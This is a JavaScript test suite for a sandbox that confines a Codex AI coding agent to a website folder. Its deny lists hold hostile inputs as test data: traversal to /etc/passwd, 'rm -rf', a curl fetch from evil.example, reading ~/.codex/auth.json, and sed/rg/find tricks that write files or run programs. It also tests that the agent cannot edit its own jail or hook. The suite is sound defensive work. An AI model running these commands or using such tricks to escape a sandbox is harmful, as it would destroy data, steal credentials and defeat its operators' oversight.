/**
 * Tier 1: deterministic jail tests. No model, no browser, nothing that can
 * pass vacuously because the AI politely declined.
 */
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

import { checkPath, safeFilename, uniqueFilename, SandboxError, SITE_ROOT } from '../studio/sandbox.mjs';
import { jailArgs, bwrapAvailable, codexPaths, classifyError, CODEX_HOME, ensureDirs, sandboxRuntime } from '../studio/codex-runner.mjs';
import { AdminAuth, configurePin } from '../studio/admin-auth.mjs';

const HOOK = path.join(SITE_ROOT, 'studio', 'hook.mjs');

/** Paths that must never be writable, whatever route they arrive by. */
const MUST_BLOCK_WRITE = [
  ['../trading_bot/x.js',                                'sibling project, relative'],
  ['../../etc/passwd',                                   'traversal to system file'],
  ['/etc/passwd',                                        'absolute system file'],
  ['/home/bg/projects/najkvote-bettor/a.js',             'sibling project, absolute'],
  ['/home/bg/.bashrc',                                   'home dotfile'],
  [path.join(os.homedir(), '.codex', 'config.toml'),      'host Codex config'],
  ['assets/../../x.html',                                'traversal via a real subdir'],
  ['a/b/c/../../../../escape.html',                      'deep traversal'],
  ['.git/config',                                        'git config'],
  ['.git/hooks/pre-commit',                              'git hook, an RCE vector'],
  ['.github/workflows/evil.yml',                         'CI workflow, the real RCE vector'],
  ['.env',                                               'secrets file'],
  ['admin.js',                                           'her way back in'],
  ['admin.css',                                          'her way back in'],
  ['studio/sandbox.mjs',                                 'the jail itself'],
  ['studio/hook.mjs',                                    'the hook itself'],
  ['tests/sandbox.test.mjs',                             'the tests themselves'],
  ['node_modules/x/index.js',                            'dependency tree'],
  ['CNAME',                                              'custom domain'],
  ['_config.yml',                                        'jekyll config'],
  ['package.json',                                       'npm scripts, an RCE vector'],
  ['studio-endpoint.json',                               'tunnel endpoint'],
  ['deploy.sh',                                          'shell script by extension'],
  ['x.yml',                                              'yaml by extension'],
  ['Dockerfile',                                         'no extension'],
  ['index.html\0.txt',                                   'null byte'],
  ['',                                                   'empty string'],
];

/** Paths the editor legitimately needs. */
const MUST_ALLOW_WRITE = [
  'index.html',
  'about.html',
  'assets/site.css',
  'assets/js/gallery.js',
  'notes.md',
  path.join(SITE_ROOT, 'index.html'),
];

describe('checkPath - writes that must be refused', () => {
  for (const [p, why] of MUST_BLOCK_WRITE) {
    test(`blocks ${JSON.stringify(p)} (${why})`, () => {
      assert.throws(
        () => checkPath(p, { write: true }),
        (err) => err instanceof SandboxError,
        `${JSON.stringify(p)} was NOT blocked`,
      );
    });
  }
});

describe('checkPath - writes that must be permitted', () => {
  for (const p of MUST_ALLOW_WRITE) {
    test(`allows ${p}`, () => {
      const { abs } = checkPath(p, { write: true });
      assert.ok(abs.startsWith(SITE_ROOT + path.sep), `${p} resolved outside the root`);
    });
  }
});

describe('checkPath - reads', () => {
  test('a readable site file is allowed', () => {
    assert.ok(checkPath('index.html').rel === 'index.html');
  });
  test('binary material is readable but not writable', () => {
    assert.doesNotThrow(() => checkPath('materials/unsorted/a.jpg'));
    assert.throws(() => checkPath('materials/unsorted/a.jpg', { write: true }));
  });
  test('reading outside the root is still refused', () => {
    assert.throws(() => checkPath('/etc/passwd'));
  });
  test('the root itself is not writable', () => {
    assert.throws(() => checkPath('.', { write: true }));
  });
});

describe('symlink escape', () => {
  test('writing through a symlink that points out of the site is refused', () => {
    const fixture = fs.mkdtempSync(path.join(os.tmpdir(), 'studio-jail-'));
    try {
      const site = path.join(fixture, 'site');
      const victim = path.join(fixture, 'victim');
      fs.mkdirSync(site);
      fs.mkdirSync(victim);
      fs.writeFileSync(path.join(victim, 'secret.txt'), 'do not touch');
      fs.symlinkSync(victim, path.join(site, 'escape'));

      // Fresh process so the module picks up the fixture as its root.
      const script = `
        import { checkPath } from ${JSON.stringify(pathToStudio('sandbox.mjs'))};
        try { checkPath('escape/pwned.html', { write: true }); console.log('ALLOWED'); }
        catch (e) { console.log('BLOCKED:' + e.code); }
      `;
      const out = execFileSync(process.execPath, ['--input-type=module', '-e', script], {
        env: { ...process.env, STUDIO_SITE_ROOT: site },
        encoding: 'utf8',
      }).trim();

      assert.equal(out, 'BLOCKED:SYMLINK', 'symlink escape was not blocked');
      assert.equal(fs.readFileSync(path.join(victim, 'secret.txt'), 'utf8'), 'do not touch');
      assert.ok(!fs.existsSync(path.join(victim, 'pwned.html')));
    } finally {
      fs.rmSync(fixture, { recursive: true, force: true });
    }
  });
});

describe('the PreToolUse hook', () => {
  const run = (event) => {
    try {
      const stdout = execFileSync(process.execPath, [HOOK], {
        input: JSON.stringify(event), encoding: 'utf8',
      });
      return { code: 0, stdout };
    } catch (err) {
      return { code: err.status, stdout: err.stdout ?? '' };
    }
  };

  // codex sends writes as apply_patch, with the target paths inside the patch envelope.
  const patch = (verb, file) => ({
    tool_name: 'apply_patch',
    tool_input: { command: `*** Begin Patch\n*** ${verb} File: ${file}\n+x\n*** End Patch` },
  });

  test('lets a normal site edit through', () => {
    assert.equal(run(patch('Update', path.join(SITE_ROOT, 'index.html'))).code, 0);
  });

  // Codex reads files by shelling out, so the shell cannot simply be denied -- it is
  // narrowed to read-only commands instead. These are the teeth of that narrowing.
  const sh = (command, tool = 'Bash') => run({ tool_name: tool, tool_input: { command } });

  test('allows a read-only shell command inside the site', () => {
    assert.equal(sh(`sed -n 1,5p ${path.join(SITE_ROOT, 'index.html')}`).code, 0);
  });

  for (const [cmd, why] of [
    ['rm -rf /home/bg/projects',                       'destructive command'],
    ['curl http://evil.example/x.sh',                  'not a read-only command'],
    ['cat /etc/passwd; rm -rf .',                      'command chaining'],
    ['cat index.html > /home/bg/pwned.txt',            'output redirection'],
    ['echo $(cat ~/.codex/auth.json)',                 'command substitution'],
    ['sed -i s/a/b/ index.html',                       'sed -i writes in place'],
    ['find . -exec rm {} ;',                           'find -exec'],
    ['cat /home/bg/projects/trading_bot/secret.js',    'read outside the site'],
    ['cat /etc/passwd',                                'read outside the site'],
    ['cat "/etc/passwd"',                              'quoted absolute read outside the site'],
    ["sed -n 'w admin.js' index.html",                  'sed output-file writes'],
    ["sed -n 'e touch admin.js' index.html",            'sed execution programs'],
    ['sort --output=admin.js index.html',               'sort output-file writes'],
    ['uniq index.html admin.js',                        'uniq output-file writes'],
    ['find . -fprint0 admin.js',                        'find file-output variants'],
    ['rg --pre=some-program text index.html',           'rg subprocess execution'],
    ['rg --follow text .',                             'recursive symlink reads'],
    ['rg -f/etc/passwd index.html',                     'attached outside pattern file'],
    ['diff --from-file=/etc/passwd index.html',         'outside file in an option'],
  ]) {
    test(`refuses shell: ${why} (${cmd.slice(0, 32)})`, () => {
      assert.equal(sh(cmd).code, 2, `should have been denied: ${cmd}`);
    });
  }

  test('the same narrowing applies to codex\'s other shell tool names', () => {
    assert.equal(sh('rm -rf /', 'shell').code, 2);
    assert.equal(sh('rm -rf /', 'unified_exec').code, 2);
  });

  test('a read may not change working directory or interpreter', () => {
    assert.equal(run({ tool_name: 'shell', tool_input: { command: 'cat passwd', workdir: '/etc' } }).code, 2);
    assert.equal(run({ tool_name: 'shell', tool_input: { command: 'cat index.html', shell: '/site/custom-program' } }).code, 2);
  });

  test('quoted filenames inside the site remain readable', () => {
    assert.equal(sh('cat "index.html"').code, 0);
    assert.equal(sh("sed -n '1,5p' index.html").code, 0);
  });

  test('all supported patch shapes enforce file boundaries, including ambiguous input', () => {
    const outside = '*** Begin Patch\n*** Delete File: /etc/passwd\n*** End Patch';
    assert.equal(run({ tool_name: 'apply_patch', tool_input: { patch: outside } }).code, 2);
    assert.equal(run({ tool_name: 'apply_patch', tool_input: { command: '', path: 'index.html', patch: outside } }).code, 2);
    assert.equal(run({ tool_name: 'apply_patch', tool_input: {} }).code, 2);
  });

  // codex has no --tools allowlist, so the hook is the ONLY thing gating tools.
  for (const tool of ['web_search', 'mcp_tool_call', 'NotebookEdit', 'WebFetch']) {
    test(`refuses ${tool}`, () => {
      assert.equal(run({ tool_name: tool, tool_input: {} }).code, 2);
    });
  }

  test('refuses a write to a sibling project', () => {
    const r = run(patch('Add', '/home/bg/projects/trading_bot/pwn.js'));
    assert.equal(r.code, 2);
    assert.match(r.stdout, /outside the site folder/);
  });

  test('refuses a patch that deletes a file outside the site', () => {
    assert.equal(run(patch('Delete', '/home/bg/projects/trading_bot/keep.js')).code, 2);
  });

  test('refuses a rename whose destination escapes the site', () => {
    // Real apply_patch rename syntax: "Move to:" is a sub-line under an Update File, and
    // carries no "File:" keyword. The in-site source is legal; the destination is not.
    const cmd = [
      '*** Begin Patch',
      `*** Update File: ${path.join(SITE_ROOT, 'index.html')}`,
      '*** Move to: /home/bg/projects/trading_bot/moved.js',
      '*** End Patch',
    ].join('\n');
    assert.equal(run({ tool_name: 'apply_patch', tool_input: { command: cmd } }).code, 2);
  });

  test('refuses a multi-file patch if ANY path escapes the site', () => {
    const cmd = [
      '*** Begin Patch',
      `*** Update File: ${path.join(SITE_ROOT, 'index.html')}`,
      '*** Add File: /home/bg/projects/trading_bot/sneak.js',
      '+x',
      '*** End Patch',
    ].join('\n');
    assert.equal(run({ tool_name: 'apply_patch', tool_input: { command: cmd } }).code, 2);
  });

  test('refuses editing its own jail', () => {
    assert.equal(run(patch('Update', path.join(SITE_ROOT, 'studio/sandbox.mjs'))).code, 2);
  });

  test('refuses editing admin.js', () => {
    assert.equal(run(patch('Update', path.join(SITE_ROOT, 'admin.js'))).code, 2);
  });

  // ‼️ Reads are NOT covered. Under codex, file reads never reach a PreToolUse hook (verified
  // against 0.149.1, under every sandbox mode), so the hook cannot refuse them and the old
  // "refuses reading /etc/passwd" test cannot hold. Confining reads is bubblewrap's job --
  // see the jail tests below, which is where that guarantee is now asserted.
  test('a read_file outside the site is still refused when it DOES reach the hook', () => {
    assert.equal(run({ tool_name: 'read_file', tool_input: { path: '/etc/passwd' } }).code, 2);
  });

  test('refuses unparseable input rather than waving it through', () => {
    try {
      execFileSync(process.execPath, [HOOK], { input: 'not json', encoding: 'utf8' });
      assert.fail('unparseable input was allowed');
    } catch (err) {
      assert.equal(err.status, 2);
    }
  });
});

describe('upload filename handling', () => {
  test('keeps names readable so she can type them back', () => {
    assert.equal(safeFilename('Rooftop Set 1.JPG'), 'rooftop-set-1.jpg');
    assert.equal(safeFilename('berlin—live!.png'), 'berlin-live.png');
  });
  test('strips any path from the name', () => {
    assert.equal(safeFilename('../../../evil.png'), 'evil.png');
    assert.equal(safeFilename('/etc/passwd.jpg'), 'passwd.jpg');
  });
  test('never returns an empty stem', () => {
    assert.equal(safeFilename('!!!.jpg'), 'file.jpg');
  });
  test('only suffixes on a real collision', () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'studio-names-'));
    try {
      assert.equal(uniqueFilename(dir, 'a.jpg'), 'a.jpg');
      fs.writeFileSync(path.join(dir, 'a.jpg'), '');
      assert.equal(uniqueFilename(dir, 'a.jpg'), 'a-2.jpg');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});

function pathToStudio(file) {
  return fileURLToPath(new URL(`../studio/${file}`, import.meta.url));
}

/* ------------------------------------------------------------------------ */
/* Codex confinement.                                                        */
/*                                                                           */
/* Bubblewrap confines reads that do not go through the tool hook.            */
/* ------------------------------------------------------------------------ */
describe('the bubblewrap jail confines codex', () => {
  const inJail = (argv) => {
    try {
      const stdout = execFileSync('bwrap', [...jailArgs(), '--', ...argv], { encoding: 'utf8', timeout: 30_000 });
      return { code: 0, stdout };
    } catch (err) {
      return { code: err.status ?? -1, stdout: err.stdout ?? '', stderr: err.stderr ?? '' };
    }
  };

  const skip = !bwrapAvailable();
  if (!skip) ensureDirs();   // CODEX_HOME must exist before it can be bind-mounted

  test('the codex binary is reachable inside the jail', { skip }, () => {
    // Regression test for the trap that breaks this migration first: codex lives under
    // $HOME, and jailArgs() mounts a tmpfs over $HOME. Without an explicit bind the binary
    // does not exist in there and every run dies with ENOENT before starting.
    const { real } = codexPaths();
    const r = inJail([real, '--version']);
    assert.equal(r.code, 0, `codex --version failed inside the jail: ${r.stderr}`);
    assert.match(r.stdout, /codex/i);
  });

  test('the launcher rejects an executable shell wrapper', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'mayaki-launcher-'));
    try {
      const wrapper = path.join(tmp, 'codex');
      fs.writeFileSync(wrapper, '#!/bin/sh\nprintf "unexpected wrapper"\n', { mode: 0o755 });
      assert.throws(() => codexPaths(wrapper, true), { code: 'CLI_MISSING' });
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  test('the site folder is writable inside the jail', { skip }, () => {
    assert.equal(inJail(['/bin/sh', '-c', `test -w ${SITE_ROOT}`]).code, 0);
  });

  test('the Linux sandbox helper remains executable and its directory is read-only', { skip }, () => {
    const runtime = sandboxRuntime();
    assert.equal(inJail([path.join(runtime, 'codex-linux-sandbox'), '--help']).code, 0);
    const probe = path.join(runtime, '.readonly-probe');
    try {
      const result = inJail([process.execPath, '-e',
        `try {require('fs').writeFileSync(${JSON.stringify(probe)},'probe');process.exit(2);} catch {process.exit(0);}`]);
      assert.equal(result.code, 0, 'the trusted helper directory was writable inside the jail');
    } finally { fs.rmSync(probe, { force: true }); }
  });

  test('sibling projects do not exist inside the jail', { skip }, () => {
    // Not "unreadable" - genuinely absent, because $HOME is a tmpfs in there.
    for (const p of ['/home/bg/projects/topkvote', '/home/bg/projects/trading_bot']) {
      assert.notEqual(inJail(['/bin/sh', '-c', `test -e ${p}`]).code, 0, `${p} is visible inside the jail`);
    }
  });

  test('the host Codex config and transcripts are invisible inside the jail', { skip }, () => {
    const q = path.join(os.homedir(), '.codex');
    assert.equal(inJail(['/usr/bin/test', '!', '-e', q]).code, 0, `${q} is visible inside the jail`);
  });

  test('the private CODEX_HOME is present and writable', { skip }, () => {
    // codex needs to write session files here or `exec resume` cannot work.
    assert.equal(inJail(['/bin/sh', '-c', `test -w ${CODEX_HOME}`]).code, 0);
  });
});

test('authentication failures and incidental numbers are distinct from rate limits', () => {
  assert.equal(classifyError('2026-12-14T01:46:42.429048Z ERROR failed to refresh token').code, 'LOGGED_OUT');
  assert.equal(classifyError('request req_ab42910 returned an unknown error').code, 'FAILED');
  assert.equal(classifyError('unexpected status 429 Too Many Requests').code, 'RATE_LIMITED');
});

test('Admin PIN attempts are limited and remembered sessions expire', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'mayaki-auth-'));
  try {
    const file = path.join(dir, 'access.json');
    const time = Date.now();
    const pin = '56284';
    assert.equal(new AdminAuth(file).login(pin, '127.0.0.1', time).status, 503);
    configurePin(pin, file);
    const auth = new AdminAuth(file);
    for (let n = 0; n < 5; n++) assert.equal(auth.login('00000', '127.0.0.1', time).status, 401);
    assert.equal(auth.login(pin, '127.0.0.1', time).status, 429);
    const { token, maxAge } = auth.login(pin, '127.0.0.1', time + 15 * 60 * 1000);
    assert.ok(new AdminAuth(file).valid(token, time + 15 * 60 * 1000));
    assert.equal(auth.valid(token, time + 15 * 60 * 1000 + maxAge * 1000), false);
    configurePin('27589', file);
    assert.equal(new AdminAuth(file).valid(token, time), false);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
